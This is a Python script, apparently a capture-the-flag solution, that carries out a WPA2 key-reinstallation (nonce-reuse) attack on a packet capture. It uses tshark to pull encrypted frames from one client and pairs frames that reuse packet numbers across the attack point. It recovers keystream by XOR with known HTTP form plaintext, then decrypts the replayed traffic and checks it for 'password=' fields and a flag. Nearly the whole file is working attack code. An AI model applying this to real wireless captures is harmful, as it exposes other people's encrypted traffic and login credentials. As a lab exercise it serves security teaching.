import subprocess
from pathlib import Path
import re

# Capture and target parameters.
CAP = "capture-1.pcap"
FORM = "expense-form.txt"
CLIENT = "f0:18:98:15:01:ef"
ATTACK_FRAME = 256       


def compute_known_data():
    """Build the known plaintext for the HTTP request, including the form data."""
    form = Path(FORM).read_bytes()
    # Prepend an LLC/SNAP header and minimal IPv4/TCP headers.
    llc = bytes.fromhex("aaaa030000000800")
    ip  = bytearray(20); ip[0] = 0x45
    ip[2:4] = (20 + 20 + len(form)) .to_bytes(2, "big"); ip[9] = 6
    tcp = bytearray(20); tcp[12] = 0x50
    # The eight zero bytes account for bytes reconstructed after the known payload.
    P_KNOWN = llc + bytes(ip) + bytes(tcp) + form + b"\x00" * 8
    return P_KNOWN


def extract_frames(pcap, mac):
    """Extract protected frames sent by the specified MAC address from the capture."""
    out = subprocess.run([
        "tshark", "-r", pcap,
        "-Y", f"wlan.fc.protected==1 && wlan.ta=={mac}",
        "-T", "fields",
        "-e", "frame.number",
        "-e", "wlan.ccmp.extiv",     
        "-e", "frame.len",
        "-e", "wlan.qos.tid",        
        "-e", "data.data",
    ], capture_output=True, text=True)

    if out.returncode != 0:
        raise RuntimeError(out.stderr)

    # Index frames by packet number and retain the packet number and encrypted payload.
    frame = {}
    for riga in out.stdout.splitlines():
        campi = riga.split("\t")   
        if len(campi) != 5:
            continue
        n, pn, ln, tid, data = campi
        if not data:
            continue
        frame[int(n)] = {
            "pn": int(pn, 16),      
            "len": int(ln),
            "tid": int(tid) if tid else 0,   
            "data": bytes.fromhex(data),
        }
    return frame


def separate_frames(frame, attack_frame):
    """Separate frames before and after the key-reinstallation attack frame."""
    pre = {n for n in frame if n < attack_frame}
    post = {n for n in frame if n > attack_frame}
    return pre, post


def xor(a, b):
    """Return the byte-by-byte XOR of two buffers."""
    return bytes(x ^ y for x, y in zip(a, b))


def check(p, verbose=True):
    """Check whether decrypted data resembles a valid HTTP form request."""
    if len(p) < 56:
        return None 
    # Evaluate protocol, HTTP, form, password, and content-length indicators.
    ok = {
        "llc":      p[:8] == bytes.fromhex("aaaa030000000800"),
        "ipv4":     p[8] == 0x45,
        "tcp":      p[17] == 0x06,
        "tcph":     (p[40] >> 4) == 5,
        "http":     p[48:].startswith((b"GET ", b"POST ", b"HEAD ", b"PUT ")),
        "host":     b"\r\nHost: " in p,
        "form":     b"application/x-www-form-urlencoded" in p,
        "password": b"password=" in p,
    }

    m = re.search(rb"\r\nContent-Length: (\d+)\r\n", p)
    if m and b"\r\n\r\n" in p:
        body = p.split(b"\r\n\r\n", 1)[1]
        ok["length"] = (len(body) - 8) == int(m.group(1))

    score = sum(ok.values()) / len(ok)

    if verbose:
        for k, v in ok.items():
            print(f"  {'OK ' if v else 'KO '} {k}")
        print(f"  score {score:.0%}")

    if not ok["llc"] or score < 0.85:
        return None

    flag = re.search(rb"netsec\{[^}\r\n]+\}", p)
    return flag.group(0).decode() if flag else None


if __name__ == "__main__":
    frame = extract_frames(CAP, CLIENT)
    pre, post = separate_frames(frame, ATTACK_FRAME)

    P_KNOWN = compute_known_data()

    # Match reused packet numbers between frames before and after the attack.
    for pn in sorted({frame[n]["pn"] for n in pre}):
        for prepackets in sorted(n for n in pre if frame[n]["pn"] == pn):
            for postpackets in sorted(n for n in post if frame[n]["pn"] == pn):
            
                predata = frame[prepackets]["data"]
                postdata = frame[postpackets]["data"]
                if len(frame[prepackets]["data"]) != len(P_KNOWN):
                    continue          

                # XOR the known plaintext with the pre-attack ciphertext to recover the keystream.
                keystream = xor(predata, P_KNOWN)
                # Apply the recovered keystream to the replayed post-attack ciphertext.
                recovered = xor(postdata, keystream)

                if check(recovered):
                    print(f"Found--> FLAG: {check(recovered)}")